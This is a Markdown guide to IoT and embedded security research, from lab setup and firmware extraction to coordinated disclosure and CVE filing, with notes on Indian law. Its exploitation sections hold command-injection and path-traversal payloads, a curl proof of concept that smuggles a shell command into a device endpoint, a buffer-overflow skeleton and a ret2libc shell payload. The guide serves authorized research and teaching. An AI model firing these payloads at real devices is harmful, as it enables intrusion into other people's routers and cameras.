<!--
  IoT / Embedded Security Research — Comprehensive Guide
  Authorized, own-device research only. Coordinated disclosure throughout.
-->

<div align="center">

# 🛡️ IoT & Embedded Security Research
## A Comprehensive Guide — from Unboxing to CVE

*Strategy · Lab · Methodology · Basic & Advanced Exploitation · Disclosure · Law*

![Status](https://img.shields.io/badge/status-active-success)
![Scope](https://img.shields.io/badge/scope-own--devices--only-blue)
![Disclosure](https://img.shields.io/badge/disclosure-coordinated-orange)
![Jurisdiction](https://img.shields.io/badge/jurisdiction-India-lightgrey)

</div>

---

> ## ⚖️ Disclaimer — Read First
>
> This document is for **authorized security research** on **hardware you own**, on an **isolated
> network**, using **accounts you control**, and for **deliberately-vulnerable practice labs**.
>
> - **Nothing here authorizes touching systems, devices, networks, or accounts you do not own.**
> - India has **no "good-faith researcher" exemption** — unauthorized access is unlawful regardless
>   of intent ([Part 9](#9-legal-boundaries-india)).
> - Every finding goes through **coordinated disclosure** before any public release.
> - Educational material — **not legal advice**.

---

## 📑 Contents

1. [Program Overview & Strategy](#1-program-overview--strategy)
2. [Guardrails](#2-guardrails)
3. [Lab Setup](#3-lab-setup)
4. [Tools & Shopping List](#4-tools--shopping-list)
5. [Target Selection](#5-target-selection)
6. [Methodology (5 Phases)](#6-methodology--five-phases)
7. [Basic Exploitation](#7-basic-exploitation)
8. [Advanced Exploitation](#8-advanced-exploitation)
9. [Legal Boundaries (India)](#9-legal-boundaries-india)
10. [Responsible Disclosure & CVE](#10-responsible-disclosure--cve)
11. [Templates & Trackers](#11-templates--trackers)
12. [References & Learning Path](#12-references--learning-path)

---

## 1. Program Overview & Strategy

The objective: take a cheap, network-connected consumer device, understand it deeply, find a **real
vulnerability**, prove it with a minimal proof-of-concept, and carry it through to a **published CVE**
via coordinated disclosure.

**Core principle — the attack surface must be yours.** You test local interfaces (web admin,
on-device APIs, firmware, serial console) on your own hardware, on your own isolated network, with
your own accounts. You never touch the vendor's cloud or anyone else's device.

**Why embedded/IoT:** cheap, abundant bugs, downloadable firmware, physical access, and vendors who
(mostly) run disclosure programs. Historically high bug density in routers, IP cameras, NAS, and
smart-home gear.

**Timeline:** ~6–10 weeks to a first reportable finding for a beginner.

```
 Phase 1        Phase 2        Phase 3         Phase 4         Phase 5
 Target    ─►   Lab      ─►    Recon &   ─►    Validate  ─►    Disclose
 Selection      Setup          Analysis        (PoC)           & CVE
```

---

## 2. Guardrails

| Rule | Why |
| --- | --- |
| Own the hardware | Research only on units you bought yourself |
| Isolate the network | A dedicated router/VLAN so the device can't reach anything important |
| Your accounts only | Never enumerate or guess device IDs that could reach a stranger's device |
| No cloud attacks | The vendor's servers and other users' data are strictly out of scope |
| Coordinated disclosure | Report to the vendor first; publish only after a fix or the agreed window |
| Keep records | Log firmware versions, dates, and reproduction steps for every finding |

---

## 3. Lab Setup

```
┌─────────────────┐        ┌──────────────────┐        ┌─────────────────┐
│  Analysis PC    │        │  Isolated Router │        │  Target Device  │
│  (Kali/Debian)  │◄──────►│  (dedicated LAN) │◄──────►│   <your device> │
│  binwalk/Ghidra │        │   NO uplink to   │        │                 │
│  Burp / nmap    │        │   home network   │        └─────────────────┘
└────────┬────────┘        └──────────────────┘
         │ USB-UART
         ▼
   [ serial console → root shell ]
```

- **Analysis machine:** Linux VM (Kali or Debian) with the toolkit in Part 4.
- **Isolation:** a separate travel router or a VLAN sandboxing the target from your real network.
- **Bench:** USB-UART adapter, multimeter, logic analyzer, soldering kit.

---

## 4. Tools & Shopping List

> Prices approximate (INR). Also check **Robu.in** / **Flipkart** — often cheaper than Amazon.in.

### Hardware bench — Essential

| Item | ~Price | Purpose | Link |
| --- | --- | --- | --- |
| USB-to-UART adapter (CP2102, **3.3V**) | ₹150–300 | Serial console | [Search](https://www.amazon.in/s?k=CP2102+USB+to+UART+module) |
| FT232RL adapter (alt.) | ₹200–350 | Serial console | [Search](https://www.amazon.in/s?k=FT232RL+USB+to+TTL+3.3V) |
| F-to-F jumper wires | ₹100 | Pad → adapter | [Search](https://www.amazon.in/s?k=female+to+female+jumper+wires+dupont) |
| Digital multimeter | ₹400–800 | Find GND/TX/RX | [Search](https://www.amazon.in/s?k=digital+multimeter) |
| 40-pin male header | ₹80 | Solder to pads | [Search](https://www.amazon.in/s?k=40+pin+male+header+strip+2.54mm) |
| Soldering iron kit | ₹600–1,000 | Attach headers | [Search](https://www.amazon.in/s?k=soldering+iron+kit+with+solder+flux) |

### Hardware bench — Helpful

| Item | ~Price | Purpose | Link |
| --- | --- | --- | --- |
| USB logic analyzer (8-ch) | ₹500–800 | Confirm TX pad & baud | [Search](https://www.amazon.in/s?k=8+channel+usb+logic+analyzer) |
| Helping hands / PCB holder | ₹300 | Steady the board | [Search](https://www.amazon.in/s?k=helping+hands+soldering+pcb+holder) |
| CH341A + SOIC-8 clip | ₹400–600 | Dump SPI flash directly | [Search](https://www.amazon.in/s?k=CH341A+programmer+SOIC8+clip) |

**Bench total:** ~₹2,500–4,000.

### Software (free / open-source)

| Tool | Use |
| --- | --- |
| `binwalk` + `firmware-mod-kit` | Extract & rebuild firmware |
| Ghidra | Disassembly / decompilation |
| `qemu` + `FirmAE` / `firmadyne` | Firmware emulation |
| `cve-bin-tool` | Map bundled libraries to known CVEs |
| Wireshark + `tcpdump` | Traffic capture |
| `nmap` | Service discovery |
| Burp Suite (Community) / `mitmproxy` | Intercept HTTP(S) & app traffic |
| `gdb-multiarch` + gef/pwndbg | Debugging / exploit dev |
| `flashrom` | SPI flash read/write |

```bash
sudo apt update && sudo apt install -y binwalk nmap wireshark gdb-multiarch flashrom python3-pip
pip3 install cve-bin-tool
```

---

## 5. Target Selection

Pick a device with: downloadable firmware, ONVIF/RTSP or a local web UI, a reachable UART/JTAG, an
active vendor, and an existing CVE history (proof the vendor accepts reports). **Buy two** — one
sealed reference, one to open.

| Category | ~Price | Why | Traits |
| --- | --- | --- | --- |
| Wi-Fi router (e.g. TP-Link Archer AX10) | ₹3,000–4,500 | Richest research trail, local surface, real PSIRT | Web admin, UPnP, UART header, downloadable FW |
| Budget IP camera | ₹2,000–4,000 | High bug density | ONVIF/RTSP, UART, mobile pairing |
| Entry NAS | ₹15,000+ | High-impact bugs | Full Linux, SSH, web apps |
| Smart plug (ESP/Tuya) | ₹500–1,000 | Simplest surface | Easy flash dump; known leaky platforms |

> **⚠️ Hardware revision:** devices ship in multiple revs (v1/v1.5/v2) with different chipsets. Read
> the sticker, download the **matching** firmware. Mixing versions is the #1 beginner mistake.
>
> **Avoid for a first project:** generic cloud-only cameras (the interesting flaw is in the vendor
> cloud — out of scope), and medical/automotive/ICS gear (higher legal & safety stakes).

---

## 6. Methodology — Five Phases

1. **Target selection** (week 1) — choose the device, buy two units.
2. **Lab setup** (week 1–2) — bench + isolated network.
3. **Recon & analysis** (week 2–4) — firmware static + dynamic, network/web, hardware.
4. **Validation** (week 4–6) — minimal reproducible PoC, exact versions.
5. **Disclosure & CVE** (week 6+) — report, window, publish, NVD.

**Work non-destructively first.** Firmware + network testing find most beginner-reachable bugs and
need no screwdriver. Open the case for UART only once the software surface is exhausted.

---

## 7. Basic Exploitation

### 7.1 Firmware extraction

```bash
binwalk firmware.bin                 # inspect
binwalk -e firmware.bin              # extract filesystem
cd _firmware.bin.extracted/squashfs-root
```

### 7.2 Static analysis (most beginner bugs are here)

```bash
cve-bin-tool .                                              # known-vuln libs
grep -rniE "password|passwd|secret|private key|api[_-]?key" .
grep -rniE "telnet|/bin/sh|system\(|popen\(|exec" ./etc ./usr/bin
ls -la www/ cgi-bin/ 2>/dev/null                           # web backend
```

**Hunting:** hardcoded creds, private keys, outdated libs with public CVEs, debug/telnet services,
config exposing network-reachable logic.

### 7.3 Service enumeration

```bash
nmap -sV -p- <DEVICE_IP>
sudo tcpdump -i eth0 host <DEVICE_IP> -w capture.pcap
```

### 7.4 Web/API testing (through Burp)

**Command injection** — diagnostic endpoints (ping/traceroute/network-tools):

```
Baseline:  host=8.8.8.8
Probes:    host=8.8.8.8;id      host=8.8.8.8|id
           host=8.8.8.8`id`     host=8.8.8.8$(id)
Blind:     host=8.8.8.8;sleep 10        # 10s hang → confirmed
```

`uid=0(root)` in the response → RCE.

**Auth bypass** — hit admin URLs with no/forged session.
**Path traversal** — `file=../../../../etc/passwd`.
**Insecure update** — upload a modified image; boots = no signature check.

### 7.5 UART root shell

```bash
# GND = continuity to shield; TX = flickers on boot; RX = steady; skip VCC.
# Wire: adapter GND→GND, RX→TX, TX→RX.
sudo screen /dev/ttyUSB0 115200          # try 57600 / 38400 if garbled
id ; cat /proc/version                   # confirm root
```

> **Safety:** GND first, **never** VCC, **never** flash firmware until you understand it — a bad
> flash is the one thing that truly bricks the device.

### 7.6 Minimal PoC

```bash
curl -s "http://<DEVICE_IP>/cgi-bin/diagnostic" --data "host=127.0.0.1;id" | grep uid
```

Reduce to the smallest request that proves impact; capture firmware version + response + `uid`.

---

## 8. Advanced Exploitation

### 8.1 Practice labs (deliberately vulnerable — train here first)

| Lab | Teaches | Link |
| --- | --- | --- |
| **IoTGoat** | OWASP IoT Top 10 on real OpenWrt firmware — creds, injection, weak services | [github.com/OWASP/IoTGoat](https://github.com/OWASP/IoTGoat) |
| **DVRF** | MIPS exploitation: stack overflow, ret2libc, ROP | [github.com/praetorian-inc/DVRF](https://github.com/praetorian-inc/DVRF) |
| **DVAR** | Emulated ARM router with a remote buffer overflow | [exploitlab.net](https://blog.exploitlab.net/) |
| **Azeria Labs** | ARM assembly + exploit-dev (overflow → ROP) | [azeria-labs.com](https://azeria-labs.com/) |
| **OWASP FSTM** | Formal firmware testing methodology | [github.com/scriptingxss/owasp-fstm](https://github.com/scriptingxss/owasp-fstm) |

### 8.2 Firmware emulation

```bash
git clone https://github.com/pr0v3rbs/FirmAE && cd FirmAE && ./download.sh
sudo ./run.sh -r <brand> firmware.bin         # boots web stack in QEMU
qemu-mipsel -L ./squashfs-root ./squashfs-root/usr/bin/httpd    # single binary
```

### 8.3 Reverse engineering (Ghidra)

1. Load the web daemon / CGI binary.
2. Find sinks: `system`, `popen`, `exec*`, `strcpy`, `sprintf`, `memcpy`.
3. Trace **backwards** to the HTTP parameter feeding each sink — unsanitized = bug.
4. For memory corruption, compare buffer sizes vs. copied length.

### 8.4 Dynamic debugging

```bash
# On target:
./gdbserver-mipsel 0.0.0.0:1234 ./httpd
# On host:
gdb-multiarch ./httpd
  (gdb) set architecture mips
  (gdb) target remote <DEVICE_IP>:1234
```

Use gef/pwndbg; trigger the crash, watch `$pc`/`$ra`.

### 8.5 Memory-corruption exploit dev (MIPS/ARM)

1. **Trigger:** oversized input → crash controlling `$ra`/PC.
2. **Offset:** cyclic pattern to find exact overwrite.
3. **Protections:** most SOHO firmware lacks ASLR/NX → classic works; else **ROP** (gadgets from binary/libc).
4. **Payload:** ret2libc `system("telnetd -l/bin/sh")` or staged shellcode.
5. **Reliability:** MIPS cache coherency (flush), fixed loader addresses.

```python
# Illustrative skeleton — fill offsets/gadgets for your target
import socket, struct
off, gadget, arg = 0, 0x00400abc, 0x0040c000
pay = b"A"*off + struct.pack("<I", gadget) + struct.pack("<I", arg)
s = socket.socket(); s.connect(("<DEVICE_IP>", 80))
s.send(b"POST /vuln HTTP/1.1\r\nContent-Length:%d\r\n\r\n"%len(pay)+pay)
```

### 8.6 Advanced hardware

- **U-Boot interception:** key-spam at boot → `setenv bootargs ... init=/bin/sh` for a root shell when the console is locked.
- **SPI flash dump:** CH341A + SOIC-8 clip → `flashrom -r dump.bin` when firmware isn't downloadable.
- **NVRAM:** on a root shell, `nvram show` dumps secrets/config.
- **Binary diffing:** diff live binaries vs. stock firmware to confirm root cause.

### 8.7 Chaining

Combine primitives: auth bypass → authenticated injection → root RCE → NVRAM/startup persistence.
An unauthenticated-request-to-root chain is a high-severity, very reportable result.

---

## 9. Legal Boundaries (India)

**Not legal advice.** India has **no good-faith researcher exemption** — lawfulness depends entirely
on testing only devices and accounts you own.

| Law | Covers | Penalty |
| --- | --- | --- |
| **IT Act s.43** | Unauthorized access (even without malice) | Civil, **uncapped** compensation |
| **IT Act s.66** | s.43 done dishonestly/fraudulently | Up to **3 yrs** and/or ₹5 lakh |
| **IT Act s.66E** | Capturing/transmitting a private area without consent | Up to **3 yrs** and/or ₹2 lakh |
| **BNS s.77** (ex-IPC 354C) | Voyeurism — a woman in a private act | **1–3 yrs** (first), **3–7 yrs** (repeat) |

Plus civil liability under the right to privacy (*K.S. Puttaswamy v. Union of India*).

**If a stranger's device is ever accidentally reached:** disconnect immediately, **record/save/share
nothing**, do not reproduce, and note what happened for your own records.

---

## 10. Responsible Disclosure & CVE

A CVE is the *end* of a process — you document a flaw and request an identifier. You never "create a
CVE by exploiting" anything.

```
Confirm bug ─► Find the CNA ─► Report to vendor ─► 90-day window
                                                       │
  NVD listing ◄─ CVE published ◄─ Vendor fixes / window lapses
```

1. **Confirm** a real, in-scope vuln in a specific product + firmware version.
2. **Find the CNA** — [cve.org partner list](https://www.cve.org/PartnerInformation/ListofPartners). Vendor-as-CNA assigns the ID.
3. **Else** request via the [MITRE CVE form](https://cveform.mitre.org/); [CERT/CC VINCE](https://kb.cert.org/vince/) mediates unresponsive vendors.
4. **Disclose** with a 90-day window.
5. **CVE reserved → published** once fixed or the window lapses.
6. **Propagates to NVD** (nvd.nist.gov) with CVSS + CPE.

---

## 11. Templates & Trackers

### 11.1 Device inventory

| # | Device | HW Rev | Firmware | Status |
| --- | --- | --- | --- | --- |
| 1 | `<device>` | `v?` | `<version>` | Planned |

### 11.2 Findings log

| ID | Device | Class (CWE) | Severity | Status | Date | CVE |
| --- | --- | --- | --- | --- | --- | --- |
| F-001 | `<device>` | `<CWE-78>` | `<High>` | Found | `YYYY-MM-DD` | `—` |

### 11.3 Vendor report template

```markdown
Subject: Security vulnerability report — [Product] [Model] (firmware [version])

Hello [Vendor] Security Team,

I am a security researcher reporting a vulnerability found in good-faith testing on a
device I own. I am disclosing privately and will coordinate public disclosure with you.

Affected product: [Product name and model]
Firmware version:  [exact version]

Summary:
[One or two sentences: the flaw and its impact.]

Steps to reproduce:
1. [step]
2. [step]
3. [observed result]

Impact:
[What an attacker achieves — e.g. remote code execution as root on the local network.]

Suggested remediation:
[e.g. validate/escape input, add signature checks.]

Disclosure timeline:
I propose coordinated disclosure with a 90-day window from today ([date]). I will not
publish before we agree a date, and I request a CVE ID for this issue.

Best regards,
[Your name] / [Contact]
```

---

## 12. References & Learning Path

**Suggested order:**

```
IoTGoat (web bugs, creds) → DVRF/DVAR (memory corruption, emulated)
      → Azeria (ARM asm + ROP) → a real device you own (full methodology)
```

**References:**

- [CVE Program — Report / Request a CVE ID](https://www.cve.org/ResourcesSupport/ReportRequest)
- [MITRE CVE Request Form](https://cveform.mitre.org/)
- [CERT/CC VINCE](https://kb.cert.org/vince/)
- [National Vulnerability Database (NVD)](https://nvd.nist.gov/)
- [OWASP Firmware Security Testing Methodology (FSTM)](https://github.com/scriptingxss/owasp-fstm)
- [OWASP IoTGoat](https://github.com/OWASP/IoTGoat)
- [DVRF — Damn Vulnerable Router Firmware](https://github.com/praetorian-inc/DVRF)
- [Azeria Labs — ARM exploitation](https://azeria-labs.com/)
- [Tenable — TP-Link Archer command injection (TRA-2023-11)](https://ar.tenable.com/security/research/tra-2023-11)
- [ISE — SOHOpelessly Broken 2.0](https://ise.io/casestudies/sohopelessly-broken-2-0)

---

<div align="center">

**Research responsibly. Own your targets. Disclose in good faith.**

</div>
